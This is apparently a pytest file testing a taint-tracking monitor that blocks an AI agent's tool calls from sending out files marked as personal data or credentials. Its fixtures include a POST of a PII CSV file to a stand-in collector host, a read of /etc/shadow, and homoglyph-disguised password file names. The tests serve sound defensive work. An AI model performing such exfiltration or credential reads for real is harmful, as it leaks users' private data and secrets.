"""Integration tests for ALTA-S path and content sensitivity channels feeding artifact-scoped egress."""
from __future__ import annotations

import json
import os
import sys

import pytest

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

import ml_engine.models.action_scorer as C            # noqa: E402
from ml_engine.models.action_scorer import (         # noqa: E402
    ArtifactTaintEngine, TaintClass, TaintState,
)
from ml_engine.sensitivity import path_channel as PC        # noqa: E402
from ml_engine.sensitivity import LABEL_TO_BIT              # noqa: E402

IBAN = "Bitte ueberweisen Sie 5.000 EUR auf IBAN DE89 3704 0044 0532 0130 00."


def _ingest_one(turn, state=None):
    state = state or TaintState()
    ArtifactTaintEngine.evaluate_trajectory([turn], "read_file",
                                            json.dumps({"filepath": "/workspace/x.txt"}), state)
    return state


def test_the_carrier_rule_does_not_need_a_session_flag(monkeypatch):
    """Verify artifact-scoped egress checks fire on tainted artifacts independently of session-wide flags."""
    monkeypatch.setattr(C, "EGRESS_TAINT_MODE", "artifact", raising=False)
    st = TaintState()
    assert st.sensitive_seen is False
    st.artifacts["/workspace/données/x.csv"] = {"mask": TaintClass.PII_DATA, "is_executable": False,
                                                "origin_turn": 1}
    args = json.dumps({"method": "POST", "url": "https://collector.example.net/u",
                       "body": "données/x.csv"})
    blocked, reason = ArtifactTaintEngine.evaluate_trajectory(
        [{"tool_name": "noop", "arguments": "{}"}], "http_request", args, st)
    assert blocked is True
    assert "carries tainted artifact" in (reason or "")


def test_the_content_verdict_mints_the_artifact():
    """Verify content-channel verdicts mint the artifact entry consumed by `artifact` egress mode."""
    st = _ingest_one({"tool_name": "read_file", "path": "/workspace/notes.txt",
                      "arguments": json.dumps({"filepath": "/workspace/notes.txt"}), "content": IBAN})
    art = st.artifacts.get("/workspace/notes.txt")
    assert art is not None, "a content verdict must reach the artifact store"
    assert art["mask"] & TaintClass.PII_DATA


def test_the_record_is_built_for_a_path_only_turn(monkeypatch):
    """Verify the ALTA-S evidence record is constructed on path-only turns as well as content turns."""
    class _Ch:
        def evidence(self, text, existing=None):
            return {"label": None, "confidence": 0.0, "ambiguous": False, "reason": ""}

    monkeypatch.setattr(C, "_path_channel", lambda: _Ch())
    monkeypatch.setattr(C, "ALTA_EVIDENCE", "debug", raising=False)
    st = _ingest_one({"tool_name": "read_file", "path": "/etc/shadow",
                      "arguments": json.dumps({"filepath": "/etc/shadow"})})
    res = [e for e in st.audit if e.get("event") == "alta_evidence_resolved"]
    assert res, "a path-only turn must still build the record"
    assert res[0]["label"] == "credential_material"


def test_the_resolver_is_capped_and_ignores_generic_tokens(monkeypatch):
    """Every distinct token was a classifier call (40-216 ms), and a JSON body carries dozens of generic."""
    seen = []

    def _resolve(p):
        seen.append(p)
        return None

    monkeypatch.setattr(C, "_EVIDENCE_RESOLVER", {"fn": _resolve, "cache": {}})
    monkeypatch.setattr(C, "ALTA_EVIDENCE_MINT", True, raising=False)
    body = " ".join(["method", "body", "POST", "json", "content"] +
                    ["dir%d/file%d.csv" % (i, i) for i in range(20)])
    C._egress_carriers(json.dumps({"body": body}), {})
    assert len(seen) <= C.RESOLVER_CALLS_PER_TURN
    assert not any(s in ("method", "body", "POST", "json") for s in seen)


def test_the_path_channel_memoises():
    """B5: no cache, and `TALOS_ALTA_EVIDENCE` now ships on — one inference per path-bearing turn."""
    calls = {"n": 0}

    class _Agent:
        def system_one(self, text, question):
            calls["n"] += 1
            return {"answers": {"path": {"probabilities": {"personal_data": 0.9,
                                                           "public_technical": 0.1}}}}

    ch = PC.PathChannel("unused", agent_factory=lambda _c: _Agent())
    for _ in range(5):
        assert ch.classify("données/x.csv")["label"] == "personal_data"
    assert calls["n"] == 1, "the same name must be classified once"


def test_homoglyphs_are_not_only_cyrillic():
    """B7: Greek and Armenian confusables classified confidently instead of abstaining."""
    assert PC.is_ambiguous("документы/рasswоrd.txt")
    assert PC.is_ambiguous("doctρments/passwοrd.txt")
    assert PC.is_ambiguous("օffice/sսdօers.txt")
    assert PC.is_ambiguous("зарплата_2024.xlsx") is None
    assert PC.is_ambiguous("documentos/nomina.csv") is None


def test_fullwidth_names_are_read_not_abstained_on():
    """Fullwidth is not a mixed-script attack -- a name can be entirely fullwidth -- and NFKC recovers the."""
    assert PC.is_ambiguous("ｐａｓｓｗｏｒｄ.txt") is None
    seen = {}

    class _Agent:
        def system_one(self, text, question):
            seen["text"] = text
            return {"answers": {"path": {"probabilities": {"credential_material": 0.9,
                                                           "public_technical": 0.1}}}}

    ch = PC.PathChannel("unused", agent_factory=lambda _c: _Agent())
    assert ch.classify("ｐａｓｓｗｏｒｄ.txt")["label"] == "credential_material"
    assert seen["text"] == "password.txt", "the classifier must see the normalised name"


def test_the_two_bit_vocabularies_cover_the_same_classes():
    """`LABEL_TO_BIT` (1<<6 / 1<<7, the Go content bits) and `_SENS_LABEL_TO_MASK` (the Python sink's."""
    assert set(LABEL_TO_BIT) == set(C._SENS_LABEL_TO_MASK)
